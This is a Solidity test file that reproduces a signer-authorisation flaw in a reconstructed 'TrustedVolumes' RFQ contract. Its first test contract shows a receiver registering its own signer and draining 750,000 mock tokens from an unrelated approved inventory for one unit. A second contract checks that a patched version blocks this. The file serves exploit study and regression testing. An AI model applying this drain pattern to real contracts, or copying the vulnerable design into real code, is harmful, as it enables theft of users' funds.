// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

import {MockToken} from "../../../src/cases/trustedvolumes/MockToken.sol";
import {PatchedTrustedVolumesRfq} from "../../../src/cases/trustedvolumes/PatchedTrustedVolumesRfq.sol";
import {ReconstructedTrustedVolumesRfq} from "../../../src/cases/trustedvolumes/ReconstructedTrustedVolumesRfq.sol";

interface Vm {
    function addr(uint256 privateKey) external returns (address);
    function prank(address msgSender) external;
    function sign(uint256 privateKey, bytes32 digest) external returns (uint8 v, bytes32 r, bytes32 s);
    function expectRevert() external;
}

contract TrustedVolumesVulnerableModelTest {
    Vm private constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));

    uint256 private constant DEMO_SIGNER_KEY = 0xA11CE;
    uint256 private constant INVENTORY_START = 1_000_000 ether;
    uint256 private constant DRAIN_AMOUNT = 750_000 ether;
    uint256 private constant TINY_BUY_AMOUNT = 1;

    address private constant INVENTORY = address(0x1000);
    address private constant RECEIVER = address(0xBEEF);

    MockToken private buyToken;
    MockToken private sellToken;
    ReconstructedTrustedVolumesRfq private rfq;

    function setUp() external {
        buyToken = new MockToken("Mock USDC", "mUSDC", 6);
        sellToken = new MockToken("Mock WETH", "mWETH", 18);
        rfq = new ReconstructedTrustedVolumesRfq();

        sellToken.mint(INVENTORY, INVENTORY_START);
        buyToken.mint(RECEIVER, TINY_BUY_AMOUNT);

        vm.prank(INVENTORY);
        sellToken.approve(address(rfq), type(uint256).max);

        vm.prank(RECEIVER);
        buyToken.approve(address(rfq), TINY_BUY_AMOUNT);
    }

    function testCannotDebitInventoryBeforePublicSignerRegistration() external {
        ReconstructedTrustedVolumesRfq.RfqOrder memory order = _signedOrder(1);

        vm.expectRevert();
        rfq.fillReconstructedOrder(order);
    }

    function testReceiverRegistrationCanDebitUnrelatedApprovedInventory() external {
        address signer = vm.addr(DEMO_SIGNER_KEY);

        vm.prank(RECEIVER);
        rfq.registerAllowedOrderSigner(signer, true);

        ReconstructedTrustedVolumesRfq.RfqOrder memory order = _signedOrder(1);
        rfq.fillReconstructedOrder(order);

        require(sellToken.balanceOf(INVENTORY) == INVENTORY_START - DRAIN_AMOUNT, "inventory delta mismatch");
        require(sellToken.balanceOf(RECEIVER) == DRAIN_AMOUNT, "receiver did not receive sell token");
        require(buyToken.balanceOf(INVENTORY) == TINY_BUY_AMOUNT, "inventory did not receive buy token");
    }

    function testBrokenInvariantAuthenticatedPrincipalCanDifferFromInventory() external {
        address signer = vm.addr(DEMO_SIGNER_KEY);

        vm.prank(RECEIVER);
        rfq.registerAllowedOrderSigner(signer, true);

        ReconstructedTrustedVolumesRfq.RfqOrder memory order = _signedOrder(1);
        bool violated = order.inventory != order.receiver && rfq.allowedOrderSigner(order.receiver, signer);

        require(violated, "model should expose the violated invariant");
    }

    function _signedOrder(uint256 nonce) internal returns (ReconstructedTrustedVolumesRfq.RfqOrder memory order) {
        order = ReconstructedTrustedVolumesRfq.RfqOrder({
            buyToken: address(buyToken),
            sellToken: address(sellToken),
            buyAmount: TINY_BUY_AMOUNT,
            quotedSellAmount: DRAIN_AMOUNT,
            receiver: RECEIVER,
            inventory: INVENTORY,
            expiry: block.timestamp + 1 days,
            nonce: nonce,
            v: 0,
            r: bytes32(0),
            s: bytes32(0)
        });

        bytes32 digest = rfq.hashOrder(order);
        (order.v, order.r, order.s) = vm.sign(DEMO_SIGNER_KEY, digest);
    }
}

contract TrustedVolumesPatchedModelTest {
    Vm private constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));

    uint256 private constant DEMO_SIGNER_KEY = 0xA11CE;
    uint256 private constant INVENTORY_START = 1_000_000 ether;
    uint256 private constant SELL_AMOUNT = 750_000 ether;
    uint256 private constant BUY_AMOUNT = 1;

    address private constant INVENTORY = address(0x1000);
    address private constant RECEIVER = address(0xBEEF);

    MockToken private buyToken;
    MockToken private sellToken;
    PatchedTrustedVolumesRfq private rfq;

    function setUp() external {
        buyToken = new MockToken("Mock USDC", "mUSDC", 6);
        sellToken = new MockToken("Mock WETH", "mWETH", 18);
        rfq = new PatchedTrustedVolumesRfq();

        sellToken.mint(INVENTORY, INVENTORY_START);
        buyToken.mint(RECEIVER, BUY_AMOUNT);

        vm.prank(INVENTORY);
        sellToken.approve(address(rfq), type(uint256).max);

        vm.prank(RECEIVER);
        buyToken.approve(address(rfq), BUY_AMOUNT);
    }

    function testReceiverCannotAuthorizeSpendFromUnrelatedInventory() external {
        address signer = vm.addr(DEMO_SIGNER_KEY);

        vm.prank(RECEIVER);
        rfq.registerAllowedOrderSigner(signer, true);

        PatchedTrustedVolumesRfq.RfqOrder memory order = _signedOrder(1);

        vm.expectRevert();
        rfq.fillOrder(order);

        require(sellToken.balanceOf(INVENTORY) == INVENTORY_START, "inventory must remain unchanged");
    }

    function testInventoryCanAuthorizeSignerForSignedOrder() external {
        address signer = vm.addr(DEMO_SIGNER_KEY);

        vm.prank(INVENTORY);
        rfq.registerAllowedOrderSigner(signer, true);

        PatchedTrustedVolumesRfq.RfqOrder memory order = _signedOrder(1);
        rfq.fillOrder(order);

        require(sellToken.balanceOf(INVENTORY) == INVENTORY_START - SELL_AMOUNT, "inventory delta mismatch");
        require(sellToken.balanceOf(RECEIVER) == SELL_AMOUNT, "receiver did not receive sell token");
    }

    function _signedOrder(uint256 nonce) internal returns (PatchedTrustedVolumesRfq.RfqOrder memory order) {
        order = PatchedTrustedVolumesRfq.RfqOrder({
            buyToken: address(buyToken),
            sellToken: address(sellToken),
            buyAmount: BUY_AMOUNT,
            quotedSellAmount: SELL_AMOUNT,
            receiver: RECEIVER,
            inventory: INVENTORY,
            expiry: block.timestamp + 1 days,
            nonce: nonce,
            v: 0,
            r: bytes32(0),
            s: bytes32(0)
        });

        bytes32 digest = rfq.hashOrder(order);
        (order.v, order.r, order.s) = vm.sign(DEMO_SIGNER_KEY, digest);
    }
}
